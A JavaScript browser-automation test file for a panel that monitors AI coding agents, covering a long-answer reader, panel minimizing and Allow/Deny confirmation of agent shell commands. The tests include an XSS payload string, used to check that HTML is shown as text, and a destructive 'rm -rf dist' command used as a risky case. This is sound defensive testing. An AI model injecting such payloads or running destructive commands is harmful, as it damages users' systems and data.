  for (const [width, height, name] of [[1400, 900, 'wide'], [700, 800, 'half'], [400, 800, 'narrow'], [800, 500, 'short']]) {
    await size(width, height); await start(); await click('#tabs [data-tab=prs]'); await sent(); const before = await look(); await shot('fold-open-' + name)
    check(`the panel has a Minimize button at ${width}px`, before.isIn && before.says === 'Minimize true')
    await click('#fold'); await run('__step(300)'); const after = await look(); await shot('fold-' + name)
    check(`minimized it is one line with the counts at ${width}px (${after.height}, ${after.tabs})`, after.isIn && after.height <= 44 && after.says === 'Open the panel false' && after.tabs === 'needs,prs,warnings')
    check(`and that is kept at ${width}px`, (await sent()) === '{"remember":{"isFolded":true}}')
    await click('#fold'); check(`it opens again on the same tab at ${width}px`, await run(`document.querySelector('#tabs [aria-selected=true]').dataset.tab`) === 'prs' && (await sent()) === '{"remember":{"isFolded":false}}')
  }
  await size(400, 800); await start({ isFolded: true }); check('a panel minimized last time starts so, also with somebody waiting', await run(`document.querySelector('#body').hidden`))
  await click('#tabs [data-tab=needs]'); await post({ ...office(12), isFolded: true }); await run('__step(5)'); check('a count opens its tab, and no later reading closes it', !await run(`document.querySelector('#body').hidden`) && (await sent()) === '')
  await click('#tabs [data-tab=team]'); await run(`document.querySelector('#tabs [data-tab=team]').focus()`); await press('Escape')
  check('the keyboard is not lost with a tab that goes', await run(`document.activeElement.id`) === 'fold')
  await start({ needs: [], warnings: [], prs: [] }); await run(`if (!document.querySelector('#body').hidden) document.querySelector('#fold').click()`); check('with nothing to count, Needs you stays', (await look()).tabs === 'needs')
  await start(office(0)); await run(`document.querySelector('#items .act').click(); __step(10)`); await sent(); await click('#fold'); check('a demo does not keep it', (await sent()) === '')
  await size(1400, 900)
}

// One long answer, read in place of the panel, with everything as it was once it is closed
async function checkReader(check) {
  const q = JSON.stringify, sent = async () => { await delivered(); return run(`__sent.splice(0).join(' ')`) }
  const text = sel => run(`document.querySelector(${q(sel)})?.textContent || ''`), click = sel => run(`document.querySelector(${q(sel)}).click(); __step(10)`), has = sel => run(`!!document.querySelector(${q(sel)})?.offsetParent`)
  const size = (width, height) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: 1, mobile: false })
  const shot = async name => (await sleep(300), fs.writeFileSync(path.join(out, name + '.png'), Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64')))
  const KEYS = { ' ': ['Space', 32, ' '], Enter: ['Enter', 13, '\r'], ArrowDown: ['ArrowDown', 40], ArrowUp: ['ArrowUp', 38], ArrowLeft: ['ArrowLeft', 37], Escape: ['Escape', 27] }
  const press = async key => { const [code, windowsVirtualKeyCode, text] = KEYS[key] || [key]; await send('Input.dispatchKeyEvent', { type: 'keyDown', key, code, windowsVirtualKeyCode, text }); await run('__step(3)'); await send('Input.dispatchKeyEvent', { type: 'keyUp', key, code, windowsVirtualKeyCode }) }
  const at = office(12).now - 6 * 60000, row = '#items [data-id="s:0"]', heads = '#reader h3 button'
  const listed = (person = 'p0', id = 'long', name = 'Demo') => ({ person, name, agentId: 'agent-0', answer: { id, at } })
  const reading = (patch = {}) => {
    const d = office(12); d.people[0].answer = { id: 'long', at }; d.answers = [listed()]
    d.ready = [0, 8].map(i => ({ id: 's:' + i, person: 'p' + i, agentId: 'agent-' + i, who: 'Worker ' + i, session: 'Demo', text: 'Here is how it works.', at, tool: 'claude', provider: '', isOld: false, place: null, answer: i ? null : { id: 'long', at } }))
    return { ...d, ...patch }
  }
  const say = (words, style = 'plain') => ({ kind: 'text', spans: [{ text: words, style }] })
  const read = patch => ({ read: { person: 'p0', id: 'long', status: 'ready', at, ...showcaseAnswer, ...patch } }), give = async patch => { await post(read(patch)); await run('__step(3)') }
  const start = async (data = reading()) => { await open('#virtual'); await run('__step(2)'); await recordRequests(); await post(data); await run('__step(60)'); await sent() }
  const openRow = async patch => { await run(`document.querySelector('${row} .peruse').focus({ preventScroll: true })`); await click(row + ' .peruse'); await give(patch) }
  const isReading = () => run(`!document.querySelector('#reader').hidden`), focused = () => run(`(e => e.closest('[data-id]')?.dataset.id + ' ' + (e.dataset.role || e.className || e.id))(document.activeElement)`)
  const listOpen = () => run(`[...document.querySelectorAll('${heads}')].map(b => b.getAttribute('aria-expanded') === 'true' && !b.closest('section').lastChild.hidden ? 1 : 0).join('')`)
  const isInside = () => run(`(() => { const r = document.querySelector('#reader').getBoundingClientRect(), t = document.querySelector('#reader .text'); return r.left >= 0 && r.right <= innerWidth && r.bottom <= innerHeight && t.scrollWidth <= t.clientWidth && document.documentElement.scrollWidth <= innerWidth && [...document.querySelectorAll('#reader .wide')].every(w => !w.offsetParent || w.getBoundingClientRect().right <= r.right) })()`)

  await size(1400, 900); await start()
  check('only a finished long answer offers Read on its row', await text(row + ' .peruse') === 'Read' && !(await has('#items [data-id="s:8"] .peruse')))
  await run(`document.querySelector('#body').scrollTop = 60`); const scrolled = await run(`document.querySelector('#body').scrollTop`)
  await run(`document.querySelector('${row} .peruse').focus({ preventScroll: true })`); await click(row + ' .peruse')
  check('Read asks for that answer only, and does not mark it as looked at', (await sent()) === '{"readAnswer":{"person":"p0","id":"long"}}')
  check('the reader opens in place of the panel, with the focus on Close', await isReading() && await run(`getComputedStyle(document.querySelector('#side')).visibility === 'hidden' && document.activeElement === document.querySelector('#reader .close')`) && await text('#reader .says') === 'Getting the answer…')
  await post({ read: { ...read().read, id: 'other' } }); check('another answer is not shown in its place', await text('#reader .says') === 'Getting the answer…')
  await give(); check('it says who and how old, and offers the chat', await text('#reader h2') === 'Worker 0' && await text('#reader time') === '6m ago' && await has('#reader .chat'))
  check('the first section is open and the others folded', await listOpen() === '1000')
  await click('#reader .all'); check('Show all opens every one', await listOpen() === '1111' && await text('#reader .all') === 'Hide all')
  await click('#reader .all'); check('and Hide all folds them', await listOpen() === '0000' && await text('#reader .all') === 'Show all')
  await run(`document.querySelectorAll('${heads}')[1].focus()`); await press('Enter'); const byEnter = await listOpen(); await press(' ')
  check('Enter and Space fold the section with the focus', byEnter === '0100' && await listOpen() === '0000')
  const top = () => run(`Math.round(document.querySelector('#reader .text').scrollTop)`)
  await click('#reader .all'); await run(`document.querySelector('#reader .close').focus()`)
  await press('ArrowDown'); await press('ArrowDown'); const down = await top(); await press('ArrowUp'); check('arrows scroll it', down === 96 && await top() === 48)
  await run(`document.activeElement.blur()`); await press(' '); check('and so does Space', await top() > 96)
  await press('n'); await press('t'); check('no panel key opens anything behind it', await isReading() && await run(`document.querySelector('#tabs [aria-selected=true]').dataset.tab`) === 'needs')
  await run(`window.__changes = 0; new MutationObserver(l => { __changes += l.length }).observe(document.querySelector('#reader'), { subtree: true, childList: true, characterData: true, attributes: true })`)
  for (let i = 0; i < 3; i++) await post(reading({ canOpen: true, warnings: [] })); await run('__step(30)'); check('readings change nothing in it', await run('__changes') === 0)
  await sent(); await click('#reader .chat'); check('Open chat asks for its chat', (await sent()) === '{"open":"agent-0"}')
  await run(`document.querySelector('#body').scrollTop = ${scrolled}`); const again = reading(); again.ready[1].text = 'Changed meanwhile.'; await post(again)
  await run(`document.querySelector('#reader .close').focus()`); await press('Escape')
  check('Escape closes it and gives the focus back to the row drawn again', !(await isReading()) && await focused() === 's:0 read' && await run(`document.querySelector('#body').scrollTop`) === scrolled && await run(`getComputedStyle(document.querySelector('#side')).visibility`) === 'visible')

  // At the top of the office, and asked for with the pill over a chat
  await start(); check('a new long answer is offered at the top', await text('#last') === 'Read the answer from Demo'); await shot('reader-offer')
  await click('#last'); check('and opens from there', (await sent()) === '{"readAnswer":{"person":"p0","id":"long"}}' && await isReading()); await give(); await press('Escape')
  await post(reading()); check('then it is no longer offered, and the focus stays in the page', !(await has('#last')) && await run('document.activeElement !== document.body'))
  await post(reading({ answers: [listed('p0', 'older')].map(a => ({ ...a, answer: { ...a.answer, at: at - 3600000 } })) })); check('nor one from an hour ago', !(await has('#last')))
  await post(reading({ answers: [listed('p1', 'second')] })); check('but the next one is', await has('#last'))
  await start(); await post({ openAnswer: { person: 'p0', id: 'gone' } }); check('the pill opens only an answer that is there', !(await isReading()))
  await run(`document.querySelector('#switch').click(); __step(5)`); await sent(); await post({ openAnswer: { person: 'p0', id: 'long' } }); check('and does so in the list view too', await isReading() && (await sent()).includes('{"readAnswer":{"person":"p0","id":"long"}}'))
  await press('Escape'); await run(`document.querySelector('#switch').click(); __step(5)`)
  // Nothing under the first title
  await start(); await openRow({ intro: [], sections: [{ title: 'All of it', blocks: [] }, ...showcaseAnswer.sections] }); check('a title with nothing under it is only a title, and the next section is open', await listOpen() === '1000' && await text('#reader h3.bare') === 'All of it')
  await start()

  // From the card, and with the panel minimized
  await click('#fold'); await sent(); await run(`document.querySelector('#list [data-id=p0]').click(); __step(120)`); check('the card offers Read too', await has('#card .peruse'))
  await run(`document.querySelector('#card').scrollTop = 40; document.querySelector('#card .peruse').focus({ preventScroll: true })`); const rolled = await run(`document.querySelector('#card').scrollTop`); await click('#card .peruse'); await give(); check('and it opens over the card', await isReading() && (await sent()).startsWith('{"readAnswer"'))
  await click('#reader .close'); check('Close brings the card back as it was, with the focus', !(await isReading()) && await run(`document.activeElement === document.querySelector('#card .peruse') && document.querySelector('#card').scrollTop`) === rolled)
  await click('#card .close'); check('and the panel under it is still minimized', await run(`document.querySelector('#body').hidden && document.querySelector('#side').classList.contains('folded')`))
  await run(`document.querySelector('#list [data-id=p1]').click(); __step(5)`); check('somebody without a long answer has no Read', !(await has('#card .peruse')))

  // What can be wrong with it
  const newer = reading({ answers: [listed('p0', 'newer')] }); newer.people[0].answer = newer.answers[0].answer; newer.ready = []
  await start(); await openRow(); const before = await text('#reader .text'); await post(newer); await run('__step(3)')
  check('a newer answer leaves the text and says so', await has('#reader .moved') && await text('#reader .moved') === 'There is a newer answer. Read it' && await text('#reader .text') === before)
  await shot('reader-moved'); await press('Escape'); check('with its row gone the focus still lands in the panel', await run(`!!document.activeElement.closest('#side')`))
  for (const [status, words] of [['gone', 'The chat has moved on, so this answer is no longer here.'], ['failed', 'Could not get this answer. Close this and try again.']]) {
    await start(); await openRow({ status, intro: [], sections: [] }); await post(newer); check(`${status} is one plain line`, await text('#reader .text') === words && !(await has('#reader .moved'))); await shot('reader-' + status)
  }
  await start(); await openRow({ isCut: true }); check('a cut one ends with the way to the rest', await run(`document.querySelector('#reader .text').lastChild.textContent`) === 'Open the chat for the rest')
  await sent(); await click('#reader .cut'); check('which opens the chat', (await sent()) === '{"open":"agent-0"}')
  await start(); await openRow({ sections: [] }); check('without sections it is just the text', !(await has('#reader .all')) && !(await has('#reader h3')) && await has('#reader .intro p'))
  await start(); await openRow({ intro: [], sections: showcaseAnswer.sections.slice(0, 1) }); check('one section needs no Show all', !(await has('#reader .all')) && await listOpen() === '1')
  await give({ intro: [{ kind: 'list', isOrdered: true, start: 4, items: [[{ text: 'Go on', style: 'plain' }]] }], sections: [] }); check('a list that goes on keeps its number', await run(`document.querySelector('#reader ol').start`) === 4); await shot('reader-goes-on')
  // Somebody out of view is only on a Ready row, and somebody at home on a card
  const out1 = reading(); out1.people.shift(); await start(out1); await openRow(); check('a row reads by its own answer, also for a chat out of view', await text('#reader h2') === 'Worker 0' && await listOpen() === '1000' && !(await has('#reader .moved')))
  out1.answers = [listed('p0', 'newer')]; await post(out1); await sent(); await click('#reader .moved button'); check('and leads to its newer answer', (await sent()) === '{"readAnswer":{"person":"p0","id":"newer"}}' && !(await has('#reader .moved')))
  out1.answers = []; await post(out1); check('a chat no longer shown cannot be opened from it', !(await has('#reader .chat')) && await isReading())
  const home = reading(); home.answers.push({ ...listed('gone'), agentId: 'agent-home' }); home.home = [{ id: 'gone', name: 'Lead at home', task: 'Explain the cart', agentId: 'agent-home', at, last: 'Explained it', place: null, answer: { id: 'long', at } }]
  await start(home); await run(`document.querySelector('#list [data-id=gone]').click(); __step(5)`); check('the team row of somebody at home leads to a card with Read', (await sent()) === '' && await has('#card .peruse') && await has('#card .chat'))
  await click('#card .peruse'); check('which reads their answer', (await sent()) === '{"readAnswer":{"person":"gone","id":"long"}}' && await text('#reader h2') === 'Lead at home'); await click('#reader .close')
  // Line breaks, and steps joined by arrows
  await start(); await openRow({ intro: [say('One line\nand another'), { kind: 'list', isOrdered: false, items: [[{ text: 'Outer\n– nested', style: 'plain' }]] }], sections: [] })
  check('line breaks stay in text and in items', await run(`[...document.querySelectorAll('#reader .text :is(p, li)')].every(e => { const r = document.createRange(); r.selectNodeContents(e); return new Set([...r.getClientRects()].map(b => Math.round(b.top))).size === 2 })`))
  const flows = async blocks => { await give({ intro: blocks, sections: [] }); return run(`[...document.querySelectorAll('#reader .flow')].map(f => [...f.querySelectorAll('.step > span')].map(s => s.textContent).join('|')).join(' / ')`) }, item = words => ({ kind: 'list', isOrdered: true, items: [[{ text: words, style: 'plain' }]] })
  check('steps joined by arrows are boxes, line by line and in a list', await flows([say('First:\nCart → coupon → tax\nPage -> server => order\nDone.'), item('Read → check → save')]) === 'Cart|coupon|tax / Page|server|order / Read|check|save' && await run(`[...document.querySelectorAll('#reader .intro > p')].map(p => p.textContent).join()`) === 'First:,Done.')
  check('a reader for the blind hears the steps only', await run(`[...document.querySelectorAll('#reader .step i')].every(i => i.getAttribute('aria-hidden') === 'true') && document.querySelectorAll('#reader [role=list] > [role=listitem] > span').length === 9`))
  check('eight parts, sixty letters and code among them still are', (await flows([say('a → '.repeat(7) + 'b'), say('x'.repeat(60) + ' → b → c'), { kind: 'text', spans: [{ text: 'read', style: 'code' }, { text: ' → ', style: 'plain' }, { text: 'a -> b -> c', style: 'code' }, { text: ' → save', style: 'plain' }] }])).split(' / ').map(f => f.split('|').length).join() === '8,3,3')
  const plainly = ['Only two → parts', 'a → '.repeat(8) + 'nine', 'x'.repeat(61) + ' → b → c', 'a → → c', 'Open the page. Go to Settings → Privacy → Cookies and choose. Then save.', 'a→b→c']
  check('anything else stays plain text', await flows([...plainly.map(words => say(words)), item('Two → parts'), item('a → b → c\n– nested'), say('a → b → c', 'code'), { kind: 'code', language: '', text: 'a → b → c' }]) === '' && await text('#reader .intro p') === plainly[0])
  check('in an Arabic line the arrows point the other way', await flows([say('السلة → الخصم → الضريبة'), say('Cart → coupon → tax')]) !== '' && await run(`[...document.querySelectorAll('#reader .flow')].map(f => { const [a, b] = f.children; return getComputedStyle(b.querySelector('i')).transform + (a.getBoundingClientRect().left > b.getBoundingClientRect().left) }).join()`) === 'matrix(-1, 0, 0, 1, 0, 0)true,nonefalse')
  const evil = '<img src=x onerror=alert(1)><script>window.__bad = 1</' + 'script>', hostile = [say(evil), { kind: 'list', isOrdered: true, items: [[{ text: evil, style: 'strong' }]] }, { kind: 'code', language: evil, text: evil }, { kind: 'table', head: [evil], rows: [[evil]] }]
  await start(); await openRow({ intro: hostile, sections: [{ title: evil, blocks: hostile }] })
  check('HTML and scripts are shown as text', await run(`!document.querySelector('#reader :is(img, script, a)') && !window.__bad && document.querySelector('#reader .text').textContent.split(${q(evil)}).length === 12`))
  await start(); await post({ error: 'lost' }); await run('__step(3)'); check('Read waits while the office is out of date', await run(`document.querySelector('${row} .peruse').disabled`))

  // Arabic, and what is too wide, at every size
  const long = 'const total = ' + 'items.map(readPrice).reduce(addAmounts) + '.repeat(8) + '0', wide = { kind: 'table', head: Array.from({ length: 8 }, (_, i) => 'Column ' + (i + 1)), rows: [Array.from({ length: 8 }, (_, i) => 'A longer value ' + i)] }
  const arabic = { intro: [{ kind: 'text', spans: [{ text: 'npm test', style: 'code' }, { text: ' هذا الأمر يشغّل كل الاختبارات قبل النشر.', style: 'plain' }] }, say('This line is in English.')], sections: [{ title: 'كيف يعمل الدفع', blocks: [{ kind: 'list', isOrdered: true, items: [[{ text: 'يقرأ الخادم السعر الحالي من ', style: 'plain' }, { text: 'prices', style: 'code' }], [{ text: 'ثم يضيف الضريبة ويحفظ المجموع.', style: 'plain' }]] }, { kind: 'code', language: 'sh', text: 'npm test -- src/cart' }, { kind: 'table', head: ['البند', 'المبلغ'], rows: [['قميص', '$40.00']] }] }, { title: 'In English', blocks: [say('Left to right.')] }] }
  for (const [width, height, name] of [[1400, 900, 'wide'], [700, 800, 'half'], [400, 800, 'narrow'], [800, 500, 'short']]) {
    await size(width, height); await start(); await run(`if (document.querySelector('#body').hidden) document.querySelector('#fold').click(); __step(5); document.querySelector('${row}').scrollIntoView({ block: 'center' })`); await shot('reader-row-' + name)
    await openRow(); await shot('reader-' + name)
    check(`it fits at ${width}x${height}, clear of the header`, await isInside() && await run(`(() => { const r = document.querySelector('#reader').getBoundingClientRect(), h = document.querySelector('#head').getBoundingClientRect(); return r.left >= h.right || r.top >= h.bottom })()`))
    await click('#reader .all'); await run(`document.querySelector('#reader .text').scrollTop = 330`); await shot(`reader-${name}-middle`); await run(`document.querySelector('#reader .text').scrollTop = 9999`); await shot(`reader-${name}-end`)
    await give({ intro: [say('A long line of code and a table with eight columns.'), { kind: 'code', language: 'js', text: long }, wide, say('x'.repeat(300))], sections: [] })
    check(`long code, a wide table and a long word do not widen it at ${width}x${height}`, await isInside() && await run(`[...document.querySelectorAll('#reader .wide')].every(w => w.scrollWidth > w.clientWidth && w.tabIndex === 0)`)); await shot(`reader-${name}-broad`)
    await give(arabic); await shot(`reader-${name}-arabic`)
    await run(`document.querySelector('#reader .close').click(); document.querySelector('#list [data-id=p0]').click(); __step(60)`); await shot('reader-card-' + name)
    // Short and wide, the card is so narrow that its name wraps with or without Read
    if (name !== 'short') check(`Read leaves the name on the card in one line at ${width}x${height}`, await run(`document.querySelector('#card h2').offsetHeight < 30 && document.querySelector('#card .peruse').getBoundingClientRect().right < innerWidth`))
  }
  const steps = [say('Cart → today’s prices → coupon → tax → saved order\nPage → server → database\nالسلة → الخصم → الضريبة → الطلب المحفوظ'), item('Read the item numbers and the amounts → look up every price on the server → save'), item('السلة → الخصم → الضريبة')]
  for (const [width, height, name] of [[1400, 900, 'wide'], [400, 800, 'narrow']]) {
    await size(width, height); await start(); await run(`if (document.querySelector('#body').hidden) document.querySelector('#fold').click(); __step(5)`); await openRow({ intro: steps, sections: [] }); check(`the boxes wrap inside it at ${width}px`, await isInside() && await run(`getComputedStyle(document.querySelector('#reader ol:last-of-type li')).direction`) === 'rtl'); await shot('reader-flow-' + name)
  }
  await size(1400, 900); await start(); await openRow(arabic)
  check('Arabic reads right to left, English and code left to right', await run(`(() => { const r = document.querySelector('#reader'), [a, b] = r.querySelectorAll('.intro p'); return [a, b, ...['h3 button', 'li', 'table', 'pre', 'li code'].map(s => r.querySelector(s))].map(e => getComputedStyle(e).direction).join() })()`) === 'rtl,ltr,rtl,rtl,rtl,ltr,ltr')

  // Every colour of text against what is really behind it
  await start(); await openRow({ isCut: true }); await click('#reader .all'); await post(newer); await run('__step(3)'); await sleep(300)
  const seen = await run(`(() => {
    const parse = c => { const [r, g, b, a = 1] = c.match(/[\\d.]+/g).map(Number); return { c: [r, g, b], a } }, lum = c => c.map(v => (v /= 255) <= .04045 ? v / 12.92 : ((v + .055) / 1.055) ** 2.4).reduce((s, v, i) => s + v * [.2126, .7152, .0722][i], 0)
    const ratio = (a, b) => { const [x, y] = [lum(a), lum(b)].sort((p, q) => q - p); return (x + .05) / (y + .05) }, ground = e => { for (; e; e = e.parentElement) { const g = parse(getComputedStyle(e).backgroundColor); if (g.a === 1) return g.c } return [255, 255, 255] }
    const spots = [...document.querySelectorAll('#reader *')].filter(e => [...e.childNodes].some(n => n.nodeType === 3 && n.data.trim())).map(e => [ratio(parse(getComputedStyle(e).color).c, ground(e)), e.className || e.tagName])
    for (const li of document.querySelectorAll('#reader ol li')) { const s = getComputedStyle(li, ':before'); spots.push([ratio(parse(s.color).c, parse(s.backgroundColor).c), 'step']) }
    const [low, where] = spots.sort((a, b) => a[0] - b[0])[0]; return { count: spots.length, low, where } })()`)
  check(`all of its text has a contrast of 4.5 or more (${seen.low.toFixed(1)} on ${seen.where}, ${seen.count} places)`, seen.count > 40 && seen.low >= 4.5)

  // The list view, where nothing is drawn, and the office, which costs no more than before
  await start(reading({ isList: true })); await openRow(); await run('__n.draws = 0; __step(30)'); check('it opens over the list too, and draws nothing', await isReading() && await run('__n.draws') === 0 && await isInside()); await shot('reader-list')
  await click('#reader .all'); await run(`document.querySelector('#reader .close').focus()`); await press('ArrowDown'); check('where the arrows scroll it as well', await top() === 48)
  await press('Escape'); check('and closing goes back to its row', await focused() === 's:0 read' && await run(`document.body.classList.contains('listed')`))
  await visit('file://' + await hooked() + '?reader#virtual'); await run('__step(2)'); await post(reading()); await run('__step(900)')
  const draws = () => run('(() => { const d = [__n.draws]; __step(60); return __n.draws - d[0] })()'), closed = await draws()
  await openRow(); await run('__step(60)'); const opened = await draws(); check(`no more draw calls with it open (${closed} then ${opened})`, closed > 0 && opened <= closed)
  const spot = () => run(`JSON.stringify(__office.player.pos)`), stood = await spot(); for (const key of ['ArrowDown', 'ArrowLeft', 'ArrowUp', 'w', 'd']) await press(key); await run('__step(10)')
  check('no key walks you about while it is open', await spot() === stood)
  await press('Escape'); for (const key of ['ArrowDown', 'ArrowLeft', 'ArrowUp']) await press(key); check('and they do again once it is closed', await spot() !== stood)
  await openRow(); await run(`[...document.querySelectorAll('button.tag')].find(t => t.firstChild.textContent === 'Worker 1').click(); __step(5)`); check('picking a person closes it for their card', !(await isReading()) && await run(`!document.querySelector('#card').hidden`))

  // A demo has its own made-up answer
  await start(office(0)); await run(`document.querySelector('#items .act').click(); __step(60)`); await sent()
  await click('#items [data-id=r6] .peruse'); check('a demo sends nothing and still shows an answer', (await sent()) === '' && await isReading() && await text('#reader .intro') !== '' && await listOpen() === '1000'); await shot('reader-demo')
  await click('#demo button'); check('and leaving the demo closes it', !(await isReading()))
}

// Allow once and Deny: only a click that was meant for that command may send anything
async function checkDecide(check) {
  const sent = async () => { await delivered(); return run(`__sent.splice(0).join(' ')`) }
  const text = sel => run(`document.querySelector(${JSON.stringify(sel)})?.textContent || ''`), click = sel => run(`document.querySelector(${JSON.stringify(sel)}).click()`)
  const size = (width, height, scale = 1) => send('Emulation.setDeviceMetricsOverride', { width, height, deviceScaleFactor: scale, mobile: false })
  const shot = async name => (await sleep(300), fs.writeFileSync(path.join(out, name + '.png'), Buffer.from((await send('Page.captureScreenshot', { format: 'png' })).data, 'base64')))
  const rest = () => run('__step(30)'), say = async (status, id = 'n5', seal = 's5') => { await post({ answered: { key: `decide:${id}:${seal}`, status } }); await run('__step(3)') }
  const long = 'for f in $(git ls-files "src/**/*.test.js"); do\n\tnode --test "$f" || exit 1\ndone && echo ' + 'x'.repeat(260) + ' && echo <img src=x>'
  const ask = (patch, id = 'n5') => { const d = office(12), n = d.needs.find(n => n.id === id); Object.assign(n, { kind: 'permission', text: 'Run: for f in…', context: 'Bash', options: [], answer: 'decide', permission: { command: long, folder: '/demo/shop', says: 'Run every test', isBackground: true, isOutsideSandbox: true, isRisky: false, seal: 's' + id.slice(1), ...patch } }); return d }
  const row = '[data-id=n5]', allow = row + ' .allow', deny = row + ' .deny', anyway = row + ' .anyway', state = row + ' .state'
  const isOff = sel => run(`document.querySelector(${JSON.stringify(sel)})?.disabled === true`), count = sel => run(`document.querySelectorAll(${JSON.stringify(sel)}).length`)
  const rect = sel => run(`(() => { const r = document.querySelector(${JSON.stringify(sel)}).getBoundingClientRect(); return { left: r.left, right: r.right, top: r.top, bottom: r.bottom } })()`)
  const overlaps = (a, b) => a.left < b.right && b.left < a.right && a.top < b.bottom && b.top < a.bottom
  const sendKey = async (key, code, more = {}) => { await send('Input.dispatchKeyEvent', { type: 'keyDown', key, code, ...more }); await run('__step(2)'); await send('Input.dispatchKeyEvent', { type: 'keyUp', key, code }); await run('__step(2)') }
  const enter = { windowsVirtualKeyCode: 13, text: '\r' }, space = { windowsVirtualKeyCode: 32, text: ' ' }
  const start = async (data = ask()) => { await open('#virtual'); await run('__step(2)'); await recordRequests(); await post(data); await run('__step(3)'); await sent() }
  const message = (decision, isConfirmed = false, id = 'n5', seal = 's5') => JSON.stringify({ decide: { id, seal, decision, isConfirmed } })
  await size(1400, 900); await start()
  await click(allow); await click(deny)
  check('a button that just appeared takes no click', (await sent()) === '')
  await rest()
  check('the command is shown whole, as text', await text(row + ' .command') === long && await run(`(() => { const c = document.querySelector('${row} .command'); return !c.querySelector('*') && c.scrollWidth <= c.clientWidth && c.scrollHeight <= c.clientHeight + 1 })()`))
  check('with its folder, background, sandbox and its own description', await run(`[...document.querySelectorAll('${row} .fact')].map(f => f.textContent).join('|')`) === 'In /demo/shop|Runs in the background|Outside the sandbox|It says: Run every test')
  check('a shortened wording is not shown beside it', await text(row + ' .what') === 'Wants to run this command' && !(await text(row)).includes('…'))
  check('the buttons are named and point at the command', await text(allow) === 'Allow once' && await text(deny) === 'Deny' && await run(`document.getElementById(document.querySelector('${allow}').getAttribute('aria-describedby')).className === 'command'`) && await count(row + ' [data-role=open]') === 1)
  await click(allow); await click(allow)
  check('Allow once sends the id, the seal and the choice, once', (await sent()) === message('allow') && await isOff(allow) && await isOff(deny) && await text(state) === 'Sending…')
  await say('sent'); check('then it says it was answered and what you pressed, on the row and at the top', await text(state) === 'Answered. You pressed Allow once' && await text(state + ' small') === 'You pressed Allow once' && await text('#note') === 'Answered. You pressed Allow once')
  await start(); await rest(); await click(deny); check('Deny sends deny', (await sent()) === message('deny'))
  await say('sent'); check('and names that press', await text(state) === 'Answered. You pressed Deny')
  await start(ask({ command: 'rm -rf dist', isRisky: true })); await rest(); await click(allow); await say('confirm'); await rest(); await click(anyway); await say('sent')
  check('also for the second button', await text(state) === 'Answered. You pressed Allow it anyway')
  const codex = ask(); codex.needs.find(n => n.id === 'n5').tool = 'codex'; await start(codex)
  check('for Codex the sandbox line only says it may', await run(`[...document.querySelectorAll('${row} .fact.loud')].map(f => f.textContent).join('|')`) === 'Runs in the background|May run outside the sandbox')
  // The server takes the buttons back after an unsure answer
  await start(); await rest(); await click(allow); await say('unsure')
  const bare = ask(); Object.assign(bare.needs.find(n => n.id === 'n5'), { answer: 'none', permission: null }); await post(bare); await run('__step(30)'); await sent()
  check('after an unsure answer the row without buttons still says why', await text(state) === "Sent, but the office can't tell if it arrived. Look in the chat" && !(await count(row + ' .allow, ' + row + ' .deny')))
  await click(row); check('and still opens the chat', await text(row + ' .go') === 'Open chat' && (await sent()) === '{"open":"agent-5"}')
  for (const [status, words] of [['gone', 'Already answered'], ['refused', "The office can't answer this one. Open the chat"], ['unsure', "Sent, but the office can't tell if it arrived. Look in the chat"], ['changed', 'It changed. Reading it again…']]) {
    await start(); await rest(); await click(allow); await say(status)
    check(`the answer "${status}" is said plainly and stays put`, await text(state) === words && await isOff(allow))
  }
  await sent(); await post(ask({ command: 'npm run other', seal: 's5b' })); await run('__step(3)')
  check('the new reading of a changed one says to read it again', await text(state) === 'It changed since you read it. Read it again.' && !(await isOff(allow)))
  await click(allow); check('and its buttons count only after a rest', (await sent()) === '')
  await start(); await rest(); await click(allow); await say('failed'); await rest(); await sent(); await click(allow)
  check('a failed send can be tried again', (await sent()) === message('allow'))
  // Confirm, on a wide screen and in the sheet on a phone, where the panel grows upwards
  for (const [width, height] of [[1400, 900], [400, 800]]) {
    await size(width, height); await start(ask({ command: 'rm -rf dist', isRisky: true })); await run(`const t = document.querySelector('#tabs [data-tab=needs]'); if (t.getAttribute('aria-selected') !== 'true') t.click()`); await rest()
    check(`no second button before the server asks at ${width}px`, !(await count(anyway)))
    await click(allow); await sent(); const was = await rect(allow); await say('confirm')
    const now = await rect(anyway)
    check(`the second button is never where Allow was at ${width}px`, !overlaps(was, now) && (now.left >= was.right || now.right <= was.left))
    check(`with one line, Allow off and Deny on at ${width}px`, await text(row + ' .risky b') === "This can't be undone easily." && await isOff(allow) && !(await isOff(deny)))
    await start(ask({ command: 'rm -rf dist' })); await run(`const t = document.querySelector('#tabs [data-tab=needs]'); if (t.getAttribute('aria-selected') !== 'true') t.click()`); await rest(); await click(allow); await say('confirm'); await sent()
    await click(anyway); check(`the second button takes no click at once at ${width}px`, (await sent()) === '')
    await rest(); await click(anyway); await click(anyway)
    check(`and then confirms, once, at ${width}px`, (await sent()) === message('allow', true))
  }
  await size(1400, 900)
  // What moves a button without moving its row in the list
  const many = () => { const d = ask(); d.needs.unshift(...[1, 2, 3, 4, 6].map(i => ({ ...d.needs[1], id: 'x' + i, person: 'p' + i, text: 'A plan' }))); return d }
  await size(1400, 500); await start(many()); await run(`document.querySelector('${allow}').scrollIntoView({ block: 'center' })`); await rest()
  await run(`document.querySelector('#body').scrollTop -= 30; __step(1)`); await click(allow)
  check('a button that just moved takes no click', (await sent()) === '')
  await rest(); await click(allow); check('and does once it rests', (await sent()) === message('allow'))
  await size(1400, 900)
  // Keys
  await start(); await rest(); await run('document.activeElement.blur()')
  for (const key of 'abcdefghijklmnopqrstuvwxyz') await sendKey(key, 'Key' + key.toUpperCase(), { text: key })
  await sendKey('Enter', 'Enter', enter); await run(`const t = document.querySelector('#tabs [data-tab=needs]'); if (t.getAttribute('aria-selected') !== 'true') t.click(); __step(3); const l = document.querySelector('#switch'); if (l.textContent === 'Office') l.click(); __step(30)`); await sent()
  await run(`document.querySelector('${row}').focus()`); await sendKey('Enter', 'Enter', enter); await sendKey(' ', 'Space', space); await sendKey('y', 'KeyY', { text: 'y' })
  check('no key shortcut allows', !(await sent()).includes('decide'))
  await start(); await rest(); await run(`document.querySelector('${allow}').focus()`); await rest(); await sendKey('Enter', 'Enter', { ...enter, modifiers: 4 }); await sendKey('Enter', 'Enter', { ...enter, modifiers: 2 }); await sendKey('Enter', 'Enter', { ...enter, autoRepeat: true })
  check('not Enter held or with a modifier', (await sent()) === '')
  await sendKey('Enter', 'Enter', enter); check('Enter on the focused button does', (await sent()) === message('allow'))
